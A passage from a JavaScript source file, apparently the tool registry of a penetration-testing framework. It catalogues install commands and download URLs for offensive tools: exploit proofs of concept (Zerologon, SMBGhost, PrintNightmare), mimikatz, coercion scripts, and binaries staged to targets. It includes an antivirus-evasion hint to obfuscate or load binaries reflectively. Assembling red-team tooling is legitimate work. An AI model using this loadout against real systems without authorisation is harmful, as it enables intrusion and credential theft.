    { key: 'mono-utils', label: 'monodis (.NET)', category: 'Windows privesc', os: 'linux', class: 'apt',
      install: 'sudo apt install -y mono-utils', bins: ['monodis'], canonical: 'monodis', variants: ['monodis', 'ilspycmd'],
      source: 'kali/mono-utils', license: 'MIT', purpose: 'Disassemble and inspect managed .NET binaries (.exe/.dll) on Kali' },
    { key: 'imagemagick', label: 'ImageMagick (convert)', category: 'Recon', os: 'linux', class: 'apt',
      install: 'sudo apt install -y imagemagick', bins: ['convert', 'magick'], canonical: 'convert', variants: ['convert', 'magick'],
      source: 'kali/imagemagick', license: 'ImageMagick', purpose: 'Convert captured X11 .xwd screen dumps into viewable .png images' },
    { key: 'xspy', label: 'xspy', category: 'Recon', os: 'linux', class: 'apt',
      install: 'sudo apt install -y xspy', bins: ['xspy'], canonical: 'xspy', variants: ['xspy'],
      source: 'kali/xspy', license: 'GPL-2.0', purpose: 'Capture keystrokes from an unauthenticated remote X11 display' },
    { key: 'jq', label: 'jq', category: 'Support', os: 'linux', class: 'apt',
      install: 'sudo apt install -y jq', bins: ['jq'], canonical: 'jq', variants: ['jq'],
      source: 'kali/jq', license: 'MIT', purpose: 'Filter and extract fields from JSON API responses and spider dumps' },
    { key: 'subl', label: 'Sublime Text (subl)', category: 'Support', os: 'linux', class: 'apt',
      install: 'sudo install -d -m 0755 /etc/apt/keyrings && curl -fsSL https://download.sublimetext.com/sublimehq-pub.gpg | gpg --dearmor | sudo tee /etc/apt/keyrings/sublimehq-pub.gpg > /dev/null && printf \'Types: deb\\nURIs: https://download.sublimetext.com/\\nSuites: apt/stable/\\nSigned-By: /etc/apt/keyrings/sublimehq-pub.gpg\\n\' | sudo tee /etc/apt/sources.list.d/sublime-text.sources > /dev/null && sudo apt update && sudo apt install -y sublime-text',
      bins: ['subl'], canonical: 'subl', variants: ['subl', 'sublime-text', '/opt/sublime_text/sublime_text'],
      source: 'sublimehq/sublime-text', license: 'Proprietary', purpose: 'Fast GUI text and code editor (subl) for multi-file exploit editing and engagement notes' },
    { key: 'libssl-dev', label: 'libssl-dev', category: 'Support', os: 'linux', class: 'apt',
      install: 'sudo apt install -y libssl-dev', bins: ['/usr/include/openssl/ssl.h'], canonical: 'libssl-dev', variants: ['/usr/include/openssl/ssl.h', '/usr/include/x86_64-linux-gnu/openssl/opensslconf.h'],
      source: 'kali/libssl-dev', license: 'Apache-2.0', purpose: 'OpenSSL C development headers for building Python C-extension wheels' },
    { key: 'python3-dev', label: 'python3-dev', category: 'Support', os: 'linux', class: 'apt',
      install: 'sudo apt install -y python3-dev', bins: ['python3-config'], canonical: 'python3-config', variants: ['python3-config'],
      source: 'kali/python3-dev', license: 'PSF-2.0', purpose: 'CPython C-extension headers (Python.h) for compiling native wheels such as aerospike' },
    { key: 'zlib1g-dev', label: 'zlib1g-dev', category: 'Support', os: 'linux', class: 'apt',
      install: 'sudo apt install -y zlib1g-dev', bins: ['/usr/include/zlib.h'], canonical: 'zlib1g-dev', variants: ['/usr/include/zlib.h'],
      source: 'kali/zlib1g-dev', license: 'Zlib', purpose: 'zlib C compression headers required by native Python and C builds' },
    { key: 'build-essential', label: 'build-essential', category: 'Exploitation', os: 'linux', class: 'apt',
      install: 'sudo apt install -y build-essential', bins: ['make', 'g++'], canonical: 'make', variants: ['make', 'g++'],
      source: 'kali/build-essential', license: 'GPL-3.0', purpose: 'Standard GNU C/C++ compiler toolchain and make' },
    { key: 'mono-mcs', label: 'mono-mcs (.NET compiler)', category: 'Windows privesc', os: 'linux', class: 'apt',
      install: 'sudo apt install -y mono-mcs mono-devel', bins: ['mcs'], canonical: 'mcs', variants: ['mcs', 'mono-csc'],
      source: 'kali/mono-mcs', license: 'MIT', purpose: 'Compile C# (.cs) Windows services and exploits into .NET .exe/.dll assemblies on Kali' },
    { key: 'javac', label: 'javac (JDK)', category: 'Exploitation', os: 'linux', class: 'apt',
      install: 'sudo apt install -y default-jdk-headless', bins: ['javac'], canonical: 'javac', variants: ['javac', 'jar'],
      source: 'kali/default-jdk-headless', license: 'GPL-2.0', purpose: 'Java compiler (javac) and JAR builder for compiling Java exploits and plugins' },
    { key: 'jdb', label: 'jdb (Java Debugger)', category: 'Exploitation', os: 'linux', class: 'apt',
      install: 'sudo apt install -y default-jdk-headless', bins: ['jdb'], canonical: 'jdb', variants: ['jdb'],
      source: 'kali/default-jdk-headless', license: 'GPL-2.0', purpose: 'Attach to Java Debug Wire Protocol (JDWP) sockets and evaluate expressions' },
    // PIPX tools
    { key: 'uv', label: 'uv', category: 'Support', os: 'linux', class: 'pipx',
      install: 'pipx install uv', bins: ['uv'], canonical: 'uv', variants: ['uv'],
      source: 'astral-sh/uv', license: 'Apache-2.0', purpose: 'Fast Python version and virtual-environment manager for side-by-side Python 3.12 runtimes' },
    { key: 'olevba', label: 'olevba', category: 'Support', os: 'linux', class: 'pipx',
      install: 'pipx install oletools', bins: ['olevba'], canonical: 'olevba', variants: ['olevba'],
      source: 'decalage2/oletools', license: 'BSD-2-Clause', purpose: 'Extract and analyze VBA macros from Office documents' },
    { key: 'pwncat-cs', label: 'pwncat-cs', category: 'Support', os: 'linux', class: 'pipx',
      install: 'pipx install pwncat-cs', bins: ['pwncat-cs'], canonical: 'pwncat-cs', variants: ['pwncat-cs'],
      source: 'calebstewart/pwncat', license: 'MIT', purpose: 'Reverse-shell handler with auto-PTY upgrade and file transfer' },
    // GIT tools
    { key: 'krbrelayx', label: 'krbrelayx', category: 'AD', os: 'linux', class: 'git',
      install: 'git clone https://github.com/dirkjanm/krbrelayx ~/tools/krbrelayx', canonical: 'krbrelayx.py', variants: ['krbrelayx.py', 'krbrelayx'],
      source: 'dirkjanm/krbrelayx', license: 'MIT', purpose: 'Kerberos relaying and unconstrained delegation abuse' },
    { key: 'dnstool', label: 'dnstool', category: 'AD', os: 'linux', class: 'git',
      install: 'git clone https://github.com/dirkjanm/krbrelayx ~/tools/krbrelayx', canonical: 'dnstool.py', variants: ['dnstool.py', 'dnstool'],
      source: 'dirkjanm/krbrelayx', license: 'MIT', purpose: 'Manipulate Active Directory Integrated DNS (ADIDNS) records over LDAP' },
    { key: 'timeroast', label: 'timeroast', category: 'AD', os: 'linux', class: 'git',
      install: 'git clone https://github.com/bvcyber/Timeroast ~/tools/Timeroast', canonical: 'timeroast.py', variants: ['timeroast.py', 'timeroast'],
      source: 'bvcyber/Timeroast', license: 'GPL-2.0', purpose: 'Unauthenticated NTP MS-SNTP computer account hash roasting' },
    { key: 'vncpwd', label: 'vncpwd', category: 'Cracking', os: 'linux', class: 'git',
      install: 'git clone https://github.com/trinitronx/vncpasswd.py ~/tools/vncpasswd.py', canonical: 'vncpasswd.py', variants: ['vncpwd', 'vncpasswd.py', 'vncpasswd'],
      source: 'trinitronx/vncpasswd.py', license: 'GPL-2.0', purpose: 'Decrypt static DES-encrypted VNC password files and hex blobs' },
    { key: 'ajpshooter.py', label: 'ajpShooter.py', category: 'Web', os: 'linux', class: 'git',
      install: 'git clone https://github.com/00theway/Ghostcat-CNVD-2020-10487 ~/tools/Ghostcat-CNVD-2020-10487', canonical: 'ajpShooter.py', variants: ['ajpShooter.py', 'ajpshooter.py'],
      source: '00theway/Ghostcat-CNVD-2020-10487', license: 'Apache-2.0', purpose: 'Apache Tomcat AJP Ghostcat (CVE-2020-1938) file read and RCE' },
    { key: 'set_empty_pw.py', label: 'set_empty_pw.py (Zerologon)', category: 'AD', os: 'linux', class: 'git',
      install: 'git clone https://github.com/risksense/zerologon ~/tools/zerologon', canonical: 'set_empty_pw.py', variants: ['set_empty_pw.py', 'set_empty_pw'],
      source: 'risksense/zerologon', license: 'Apache-2.0', purpose: 'Zerologon (CVE-2020-1472) DC machine-account password reset script' },
    { key: 'reinstall_original_pw.py', label: 'reinstall_original_pw.py (Zerologon)', category: 'AD', os: 'linux', class: 'git',
      install: 'git clone https://github.com/risksense/zerologon ~/tools/zerologon', canonical: 'reinstall_original_pw.py', variants: ['reinstall_original_pw.py', 'reinstall_original_pw'],
      source: 'risksense/zerologon', license: 'Apache-2.0', purpose: 'Zerologon (CVE-2020-1472) DC machine-account NTLM hash restore script' },
    { key: 'keepass-dump-masterkey', label: 'keepass_dump_masterkey.py', category: 'Cracking', os: 'linux', class: 'git',
      install: 'git clone https://github.com/matro7sh/keepass-dump-masterkey ~/tools/keepass-dump-masterkey', canonical: 'keepass_dump_masterkey.py', variants: ['keepass_dump_masterkey.py', 'keepass-dump-masterkey', 'poc.py'],
      source: 'matro7sh/keepass-dump-masterkey', license: 'MIT', purpose: 'CVE-2023-32784 KeePass 2.x memory dump master-password recovery' },
    { key: 'smbghost-scanner', label: 'scanner.py (SMBGhost)', category: 'Recon', os: 'linux', class: 'git',
      install: 'git clone https://github.com/ly4k/SMBGhost ~/tools/SMBGhost', canonical: 'scanner.py', variants: ['smbghost-scanner', 'scanner.py'],
      source: 'ly4k/SMBGhost', license: 'MIT', purpose: 'CVE-2020-0796 SMBv3 compression vulnerability scanner' },
    { key: 'smbghost-rce', label: 'SMBGhost_RCE.py', category: 'Exploitation', os: 'linux', class: 'git',
      install: 'git clone https://github.com/chompie1337/SMBGhost_RCE_PoC ~/tools/SMBGhost_RCE_PoC', canonical: 'SMBGhost_RCE.py', variants: ['SMBGhost_RCE.py', 'smbghost_rce.py', 'smbghost-rce'],
      source: 'chompie1337/SMBGhost_RCE_PoC', license: 'MIT', purpose: 'CVE-2020-0796 SMBv3 compression remote code execution PoC' },
    { key: 'sireprat', label: 'SirepRAT.py', category: 'Windows privesc', os: 'linux', class: 'git',
      install: 'git clone https://github.com/SafeBreach-Labs/SirepRAT ~/tools/SirepRAT', canonical: 'SirepRAT.py', variants: ['SirepRAT.py', 'sireprat'],
      source: 'SafeBreach-Labs/SirepRAT', license: 'BSD-3-Clause', purpose: 'Windows IoT Core WPCon / Sirep unauthenticated SYSTEM command execution' },
    { key: 'redis-rogue-server', label: 'redis-rogue-server.py', category: 'Database', os: 'linux', class: 'git',
      install: 'git clone https://github.com/n0b0dyCN/redis-rogue-server ~/tools/redis-rogue-server', canonical: 'redis-rogue-server.py', variants: ['redis-rogue-server.py', 'redis-rogue-server'],
      source: 'n0b0dyCN/redis-rogue-server', license: 'GPL-3.0', purpose: 'Redis 4.x/5.x rogue replication master for module-load RCE' },
    { key: 'aerospike-udf-rce', label: 'aerospike_UDF_RCE.py', category: 'Database', os: 'linux', class: 'git',
      install: 'git clone https://github.com/b4ny4n/CVE-2020-13151 ~/tools/CVE-2020-13151', canonical: 'aerospike_UDF_RCE.py', variants: ['aerospike_UDF_RCE.py', 'cve2020-13151.py', 'aerospike-udf-rce'],
      source: 'b4ny4n/CVE-2020-13151', license: 'MIT', purpose: 'Unauthenticated Aerospike Lua UDF remote code execution (CVE-2020-13151)' },
    { key: 'rogue-mysql-server', label: 'rogue_mysql_server.py', category: 'Database', os: 'linux', class: 'shim',
      install: 'installed by download-loadout.sh -> ~/.local/bin/rogue_mysql_server.py', bins: ['rogue_mysql_server.py'], canonical: 'rogue_mysql_server.py', variants: ['rogue_mysql_server.py'],
      source: 'obol/python3-stdlib-shim', license: 'AGPL-3.0', purpose: 'Rogue MySQL LOAD DATA LOCAL INFILE arbitrary file-read server (Adminer/MySQL clients)' },
    { key: 'activemq-cve-2023-46604', label: 'activemq_cve_2023_46604.py', category: 'Web', os: 'linux', class: 'shim',
      install: 'installed by download-loadout.sh -> ~/.local/bin/activemq_cve_2023_46604.py', bins: ['activemq_cve_2023_46604.py'], canonical: 'activemq_cve_2023_46604.py', variants: ['activemq_cve_2023_46604.py'],
      source: 'obol/python3-stdlib-shim', license: 'AGPL-3.0', purpose: 'Apache ActiveMQ OpenWire ClassPathXmlApplicationContext RCE client (CVE-2023-46604)' },
    { key: 'jdwp-shellifier', label: 'jdwp_shellifier.py', category: 'Exploitation', os: 'linux', class: 'shim',
      install: 'installed by download-loadout.sh -> ~/.local/bin/jdwp_shellifier.py', bins: ['jdwp_shellifier.py', 'jdwp-shellifier.py'], canonical: 'jdwp_shellifier.py', variants: ['jdwp_shellifier.py', 'jdwp-shellifier.py', 'jdwp-shellifier'],
      source: 'obol/python3-stdlib-shim', license: 'AGPL-3.0', purpose: 'Python 3 JDWP debugger protocol client for evaluating expressions over forwarded debug sockets' },
    { key: 'obol-py312', label: 'obol-py312', category: 'Support', os: 'linux', class: 'shim',
      install: 'installed by download-loadout.sh -> ~/.local/bin/obol-py312', bins: ['obol-py312'], canonical: 'obol-py312', variants: ['obol-py312'],
      source: 'obol/py312-compat-venv', license: 'AGPL-3.0', purpose: 'Python 3.12 compatibility venv wrapper preloaded with aerospike, jpype1, jaydebeapi, legacy-cgi, standard-telnetlib, and patched oscrypto' },
    { key: 'obol-panel-check', label: 'obol-panel-check', category: 'Web', os: 'linux', class: 'shim',
      install: 'installed by download-loadout.sh -> ~/.local/bin/obol-panel-check', bins: ['obol-panel-check'], canonical: 'obol-panel-check', variants: ['obol-panel-check'],
      source: 'obol/python3-stdlib-shim', license: 'AGPL-3.0', purpose: 'Multi-panel (VestaCP/Usermin/Webmin) plus SSH/FTP reachability and bounded single-pass credential checker' },
    { key: 'obol-vesta-rce', label: 'obol-vesta-rce', category: 'Web', os: 'linux', class: 'shim',
      install: 'installed by download-loadout.sh -> ~/.local/bin/obol-vesta-rce', bins: ['obol-vesta-rce'], canonical: 'obol-vesta-rce', variants: ['obol-vesta-rce'],
      source: 'obol/python3-stdlib-shim', license: 'AGPL-3.0', purpose: 'Offline Python 3 stdlib VestaCP authenticated RCE client supporting v1 JSON/form and classic HTML forms' },
    // Release binary / material
    { key: 'h2-jar', label: 'h2.jar (JDBC)', category: 'Database', os: 'linux', class: 'material',
      url: 'https://repo1.maven.org/maven2/com/h2database/h2/2.2.224/h2-2.2.224.jar', dest: 'h2.jar', bins: ['h2.jar'], canonical: 'h2.jar', variants: ['h2.jar'],
      source: 'com.h2database/h2', license: 'MPL-2.0', purpose: 'H2 database JDBC driver JAR for jaydebeapi / Java JDBC connections from Kali' },
    { key: 'rmg', label: 'rmg', category: 'Web', os: 'linux', class: 'material',
      gh_repo: 'qtc-de/remote-method-guesser', gh_asset: 'rmg-.*\\.jar$', dest: 'rmg.jar', bins: ['rmg', 'rmg.jar'], canonical: 'rmg', variants: ['rmg', 'rmg.jar'],
      source: 'qtc-de/remote-method-guesser', license: 'MIT', purpose: 'Java RMI registry, Activator, and DGC enumeration and deserialization scanner' },
  ];
  // the coercion and AD PoCs obol references by filename (run-from-repo python)
  [['petitpotam.py', 'topotam/PetitPotam', 'MS-EFSR coercion (PetitPotam)', 'PetitPotam.py', ['PetitPotam.py', 'petitpotam.py', 'PetitPotam', 'petitpotam']],
   ['printerbug.py', 'dirkjanm/krbrelayx', 'MS-RPRN coercion (PrinterBug)', 'printerbug.py', ['printerbug.py', 'printerbug']],
   ['dfscoerce.py', 'Wh04m1001/DFSCoerce', 'MS-DFSNM coercion (DFSCoerce)', 'dfscoerce.py', ['dfscoerce.py', 'dfscoerce']],
   ['nopac.py', 'Ridter/noPac', 'noPac (CVE-2021-42278/42287)', 'noPac.py', ['noPac.py', 'nopac.py', 'noPac', 'nopac']],
   ['cve-2021-1675.py', 'cube0x0/CVE-2021-1675', 'PrintNightmare (CVE-2021-1675)', 'CVE-2021-1675.py', ['CVE-2021-1675.py', 'cve-2021-1675.py']]].forEach(function (r) {
    INSTALL.push({ key: r[0], label: r[3], category: 'AD', os: 'linux', class: 'git',
      install: 'git clone https://github.com/' + r[1] + ' ~/tools/' + r[1].split('/')[1],
      canonical: r[3], variants: r[4], source: r[1], license: 'see upstream', purpose: r[2] });
  });
  INSTALL.forEach(function (e) { e.on_kali = false; A[e.key] = e; });

  // Git aliases
  A['krbrelayx.py'] = A.krbrelayx;
  A['dnstool.py'] = A.dnstool;
  A['timeroast.py'] = A.timeroast;
  A.vncpasswd = A.vncpwd;
  A['vncpasswd.py'] = A.vncpwd;
  A['ajpShooter.py'] = A['ajpshooter.py'];
  A['PetitPotam.py'] = A['petitpotam.py'];
  A['noPac.py'] = A['nopac.py'];
  A['CVE-2021-1675.py'] = A['cve-2021-1675.py'];
  A['keepass_dump_masterkey.py'] = A['keepass-dump-masterkey'];
  A['SMBGhost_RCE.py'] = A['smbghost-rce'];
  A['smbghost_rce.py'] = A['smbghost-rce'];
  A['scanner.py'] = A['smbghost-scanner'];

  // -- 3. Staged materials / compiled binaries - py REGISTRY.
  //    upstream `latest` unless a version is pinned; the .sh records sha256 (trust-on-first-use).
  var PEASS = 'https://github.com/peass-ng/PEASS-ng/releases/latest/download';
  var AV = 'offensive binary, expect Microsoft Defender to flag/quarantine it; obfuscate or load reflectively.';
  var MAT = [
    // Linux enum / privesc (fetched to Kali, served to a Linux target)
    { key: 'linpeas', label: 'linPEAS', category: 'Linux enum', os: 'linux', class: 'material',
      url: PEASS + '/linpeas.sh', dest: 'linpeas.sh', bins: ['linpeas.sh'], source: 'peass-ng/PEASS-ng', license: 'GPL-3.0', purpose: 'Linux privesc enumeration' },
    { key: 'linenum', label: 'LinEnum', category: 'Linux enum', os: 'linux', class: 'material',
      url: 'https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh', dest: 'LinEnum.sh', bins: ['LinEnum.sh'], source: 'rebootuser/LinEnum', license: 'GPL-3.0', purpose: 'Linux local enumeration' },
    { key: 'linux-exploit-suggester', label: 'linux-exploit-suggester', category: 'Linux enum', os: 'linux', class: 'material',
      url: 'https://raw.githubusercontent.com/The-Z-Labs/linux-exploit-suggester/master/linux-exploit-suggester.sh', dest: 'linux-exploit-suggester.sh', bins: ['linux-exploit-suggester.sh'], source: 'The-Z-Labs/linux-exploit-suggester', license: 'GPL-2.0', purpose: 'kernel/local exploit suggestion' },
    { key: 'pspy', label: 'pspy64', category: 'Linux enum', os: 'linux', class: 'material',
      url: 'https://github.com/DominicBreuker/pspy/releases/latest/download/pspy64', dest: 'pspy64', bins: ['pspy64', 'pspy'], source: 'DominicBreuker/pspy', license: 'MIT', purpose: 'unprivileged process/cron snooping' },
    { key: 'socat', label: 'socat (static)', category: 'Tunnel', os: 'linux', class: 'material',
      url: 'https://raw.githubusercontent.com/andrew-d/static-binaries/master/binaries/linux/x86_64/socat', dest: 'socat', bins: ['socat'], source: 'andrew-d/static-binaries', license: 'GPL-2.0', purpose: 'static relays / shell upgrade on the target' },
    { key: 'oledump', label: 'oledump', category: 'Support', os: 'linux', class: 'material',
      url: 'https://raw.githubusercontent.com/DidierStevens/DidierStevensSuite/master/oledump.py', dest: 'oledump.py', bins: ['oledump.py', 'oledump'], source: 'DidierStevens/DidierStevensSuite', license: 'Public Domain', purpose: 'Inspect OLE streams and extract VBA macros from Office files' },
    { key: 'ligolo-agent', label: 'ligolo-agent', category: 'Tunnel', os: 'linux', class: 'stage-lin',
      gh_repo: 'nicocha30/ligolo-ng', gh_asset: 'ligolo-ng_agent_.*linux_amd64.*\\.tar\\.gz$', extract_member: '(^|/)agent$', dest: 'agent', bins: ['agent', 'ligolo-agent'], source: 'nicocha30/ligolo-ng', license: 'GPL-3.0', purpose: 'Ligolo-ng Linux target-side tunnel agent' },
    // Windows enum / privesc / AD (fetched to Kali, staged into www/ to serve to a Windows target)
    { key: 'winpeas', label: 'winPEAS (x64)', category: 'Windows enum', os: 'windows', class: 'stage-win',
      url: PEASS + '/winPEASx64.exe', dest: 'winPEASx64.exe', bins: ['winPEASx64.exe'], source: 'peass-ng/PEASS-ng', license: 'GPL-3.0', purpose: 'Windows privesc enumeration', av_note: AV },
    { key: 'winpeas-any', label: 'winPEAS (AnyCPU)', category: 'Windows enum', os: 'windows', class: 'stage-win',
      url: PEASS + '/winPEASany.exe', dest: 'winPEASany.exe', bins: ['winPEASany.exe'], source: 'peass-ng/PEASS-ng', license: 'GPL-3.0', purpose: 'Architecture-independent .NET winPEAS binary (x86/x64)', av_note: AV },
    { key: 'seatbelt', label: 'Seatbelt', category: 'Windows enum', os: 'windows', class: 'stage-win',
      url: 'https://github.com/r3motecontrol/Ghostpack-CompiledBinaries/raw/master/Seatbelt.exe', dest: 'Seatbelt.exe', bins: ['Seatbelt.exe'], source: 'GhostPack/Seatbelt', license: 'BSD-3-Clause', purpose: 'host security-posture enum (.NET)', av_note: AV },
    { key: 'powerview', label: 'PowerView', category: 'Windows enum', os: 'windows', class: 'stage-win',
      url: 'https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1', dest: 'PowerView.ps1', bins: ['PowerView.ps1'], source: 'PowerShellMafia/PowerSploit', license: 'BSD-3-Clause', purpose: 'AD situational awareness (PowerShell)', av_note: AV },
    { key: 'procdump', label: 'ProcDump', category: 'Windows privesc', os: 'windows', class: 'stage-win',
      url: 'https://download.sysinternals.com/files/Procdump.zip', extract_member: 'procdump64\\.exe$', dest: 'procdump64.exe', bins: ['procdump64.exe', 'procdump.exe'], source: 'Sysinternals', license: 'Sysinternals EULA', purpose: 'LSASS minidump (signed MS binary)' },
    { key: 'godpotato', label: 'GodPotato', category: 'Windows privesc', os: 'windows', class: 'stage-win',
      url: 'https://github.com/BeichenDream/GodPotato/releases/latest/download/GodPotato-NET4.exe', dest: 'GodPotato-NET4.exe', bins: ['GodPotato-NET4.exe', 'GodPotato.exe'], source: 'BeichenDream/GodPotato', license: 'MIT', purpose: 'SeImpersonate -> SYSTEM (modern Windows)', av_note: AV },
    { key: 'winpeas-bat', label: 'winPEAS (.bat)', category: 'Windows enum', os: 'windows', class: 'stage-win',
      url: PEASS + '/winPEAS.bat', dest: 'winPEAS.bat', bins: ['winPEAS.bat'], source: 'peass-ng/PEASS-ng', license: 'GPL-3.0', purpose: 'winPEAS for constrained shells', av_note: AV },
    { key: 'rubeus', label: 'Rubeus', category: 'AD', os: 'windows', class: 'stage-win',
      url: 'https://github.com/r3motecontrol/Ghostpack-CompiledBinaries/raw/master/Rubeus.exe', dest: 'Rubeus.exe', bins: ['Rubeus.exe'], source: 'GhostPack/Rubeus', license: 'BSD-3-Clause', purpose: 'Kerberos abuse from a foothold', av_note: AV },
    { key: 'mimikatz', label: 'mimikatz', category: 'Credentials', os: 'windows', class: 'stage-win',
      gh_repo: 'gentilkiwi/mimikatz', gh_asset: 'mimikatz_trunk\\.zip$', extract_member: 'x64/mimikatz\\.exe$', dest: 'mimikatz.exe', bins: ['mimikatz.exe'], source: 'gentilkiwi/mimikatz', license: 'CC-BY-4.0', purpose: 'credential dumping / Kerberos', av_note: AV },
    { key: 'pypykatz', label: 'pypykatz', category: 'Credentials', os: 'linux', class: 'pipx', on_kali: true,
      install: 'pipx install pypykatz', dest: '', bins: ['pypykatz'], source: 'skelsec/pypykatz', license: 'MIT', purpose: 'pure-python LSASS/registry secrets parser' },
    { key: 'sharphound', label: 'SharpHound', category: 'AD', os: 'windows', class: 'stage-win',
      gh_repo: 'SpecterOps/SharpHound', gh_asset: 'SharpHound.*\\.zip$', extract_member: 'SharpHound\\.exe$', dest: 'SharpHound.exe', bins: ['SharpHound.exe'], source: 'SpecterOps/SharpHound', license: 'GPL-3.0', purpose: 'BloodHound collection from a Windows foothold', av_note: AV },
    { key: 'sharphound-ps1', label: 'SharpHound.ps1', category: 'AD', os: 'windows', class: 'stage-win',
      url: 'https://raw.githubusercontent.com/SpecterOps/BloodHound-Legacy/master/Collectors/SharpHound.ps1', dest: 'SharpHound.ps1', bins: ['SharpHound.ps1'], source: 'SpecterOps/BloodHound-Legacy', license: 'GPL-3.0', purpose: 'PowerShell BloodHound collector for constrained or script-only footholds', av_note: AV },
    // SharpWSUS publishes NO GitHub releases (the release API 404s) - there is nothing to auto-fetch, so
    // flag it manual: the setup script skips it (no doomed download) and the Loadout card tells the operator
    // where to get it. Keeping the entry preserves the methodology/card for the WSUS lateral-movement lane.
    // nettitude/SharpWSUS publishes no GitHub release, but Flangvik/SharpCollection tracks a compiled build
    // (same precompiled-binary mirror pattern as the Ghostpack tools) - fetch from there so it stages like the rest.
    { key: 'sharpwsus', label: 'SharpWSUS', category: 'AD', os: 'windows', class: 'stage-win',
      url: 'https://raw.githubusercontent.com/Flangvik/SharpCollection/master/NetFramework_4.7_Any/SharpWSUS.exe', dest: 'SharpWSUS.exe', bins: ['SharpWSUS.exe'], source: 'nettitude/SharpWSUS (build: Flangvik/SharpCollection)', license: 'BSD-3-Clause', purpose: 'WSUS admin -> lateral movement', av_note: AV },
    // SharpSCCM attaches the compiled .exe (and a merged build) directly to each release - not a .zip - so
    // match either; the fetch helper's default case moves a bare .exe straight to dest.
    { key: 'sharpsccm', label: 'SharpSCCM', category: 'AD', os: 'windows', class: 'stage-win',
      gh_repo: 'Mayyhem/SharpSCCM', gh_asset: 'SharpSCCM.*\\.(zip|exe)$', extract_member: 'SharpSCCM\\.exe$', dest: 'SharpSCCM.exe', bins: ['SharpSCCM.exe'], source: 'Mayyhem/SharpSCCM', license: 'BSD-3-Clause', purpose: 'SCCM client-push / policy creds', av_note: AV },
    { key: 'wesng', label: 'WES-NG', category: 'Windows privesc', os: 'linux', class: 'pipx',
      install: 'pipx install wesng', dest: '', bins: ['wes', 'wes.py', 'wesng'], canonical: 'wes', variants: ['wesng', 'wes', 'wes.py', 'windows-exploit-suggester.py'], source: 'bitsadmin/wesng', license: 'BSD-3-Clause', purpose: 'Windows missing-patch suggester (offline, from systeminfo)' },
    { key: 'nc.exe', label: 'nc64.exe', category: 'Tunnel', os: 'windows', class: 'stage-win',
      url: 'https://github.com/int0x33/nc.exe/raw/master/nc64.exe', dest: 'nc64.exe', bins: ['nc64.exe', 'nc.exe'], source: 'int0x33/nc.exe', license: 'GPL-2.0', purpose: 'Windows netcat for callbacks', av_note: AV },
    // Pivot binaries (multi: proxy on Kali, agent on the target)
    { key: 'chisel', label: 'chisel', category: 'Tunnel', os: 'multi', class: 'material',
      gh_repo: 'jpillora/chisel', gh_asset: 'chisel_.*_linux_amd64\\.gz$', dest: 'chisel', bins: ['chisel'], source: 'jpillora/chisel', license: 'MIT', purpose: 'reverse SOCKS / port-forward pivoting' },
    { key: 'ligolo-ng', label: 'ligolo-ng', category: 'Tunnel', os: 'multi', class: 'material',
      install: 'sudo apt-get update && sudo apt-get install -y ligolo-ng || (mkdir -p ~/.local/bin ~/.obol/arsenal/www && curl -fsSL https://api.github.com/repos/nicocha30/ligolo-ng/releases/latest | grep -oE "https://[^\\\"]+ligolo-ng_(proxy_[^\\\"]+linux_amd64\\.tar\\.gz|agent_[^\\\"]+windows_amd64\\.zip|agent_[^\\\"]+linux_amd64\\.tar\\.gz)" | while read u; do case "$u" in *proxy*) curl -fsSL "$u" | tar -xz -C ~/.local/bin proxy && mv -f ~/.local/bin/proxy ~/.local/bin/ligolo-proxy ;; *windows*) curl -fsSL "$u" -o /tmp/lig-win.zip && unzip -qo /tmp/lig-win.zip agent.exe -d ~/.obol/arsenal/www/ ;; *agent*linux*) curl -fsSL "$u" | tar -xz -C ~/.obol/arsenal/www agent ;; esac; done)', gh_repo: 'nicocha30/ligolo-ng', gh_asset: 'ligolo-ng_proxy_.*linux_amd64.*\\.tar\\.gz$', extract_member: '(^|/)proxy$', dest: 'ligolo-proxy', bins: ['proxy', 'ligolo-proxy', 'ligolo-ng'], source: 'nicocha30/ligolo-ng', license: 'GPL-3.0', purpose: 'route-backed pivoting (proxy on Kali, agent on target)' },
    { key: 'ligolo-agent-win', label: 'ligolo-agent-win', category: 'Tunnel', os: 'windows', class: 'stage-win',
      gh_repo: 'nicocha30/ligolo-ng', gh_asset: 'ligolo-ng_agent_.*windows_amd64.*\\.zip$', extract_member: 'agent\\.exe$', dest: 'agent.exe', bins: ['agent.exe'], source: 'nicocha30/ligolo-ng', license: 'GPL-3.0', purpose: 'Ligolo-ng Windows target-side tunnel agent', av_note: AV },
    { key: 'ligolo-agent-lin', label: 'ligolo-agent-lin', category: 'Tunnel', os: 'linux', class: 'stage-lin', gh_repo: 'nicocha30/ligolo-ng', gh_asset: 'ligolo-ng_agent_.*linux_amd64.*\\.tar\\.gz$', extract_member: '(^|/)agent$', dest: 'agent', bins: ['agent'], source: 'nicocha30/ligolo-ng', license: 'GPL-3.0', purpose: 'Ligolo-ng Linux target-side tunnel agent' },
    { key: 'chisel-win', label: 'chisel-win', category: 'Tunnel', os: 'windows', class: 'stage-win',
      gh_repo: 'jpillora/chisel', gh_asset: 'chisel_.*_windows_amd64\\.(zip|gz)$', extract_member: 'chisel\\.exe$', dest: 'chisel.exe', bins: ['chisel.exe'], source: 'jpillora/chisel', license: 'MIT', purpose: 'Chisel Windows client for reverse SOCKS / port-forward pivoting', av_note: AV },
    { key: 'printspoofer', label: 'PrintSpoofer', category: 'Windows privesc', os: 'windows', class: 'stage-win',
      url: 'https://github.com/itm4n/PrintSpoofer/releases/latest/download/PrintSpoofer64.exe', dest: 'PrintSpoofer64.exe', bins: ['PrintSpoofer64.exe', 'PrintSpoofer.exe'], source: 'itm4n/PrintSpoofer', license: 'MIT', purpose: 'SeImpersonate -> SYSTEM via named-pipe spooler abuse', av_note: AV },
    { key: 'juicypotato', label: 'JuicyPotato', category: 'Windows privesc', os: 'windows', class: 'stage-win',
      url: 'https://github.com/ohpe/juicy-potato/releases/latest/download/JuicyPotato.exe', dest: 'JuicyPotato.exe', bins: ['JuicyPotato.exe'], source: 'ohpe/juicy-potato', license: 'GPL-3.0', purpose: 'SeImpersonate -> SYSTEM on legacy Windows (Server 2016 / Win10 < 1809)', av_note: AV },
    { key: 'juicypotatong', label: 'JuicyPotatoNG', category: 'Windows privesc', os: 'windows', class: 'stage-win',
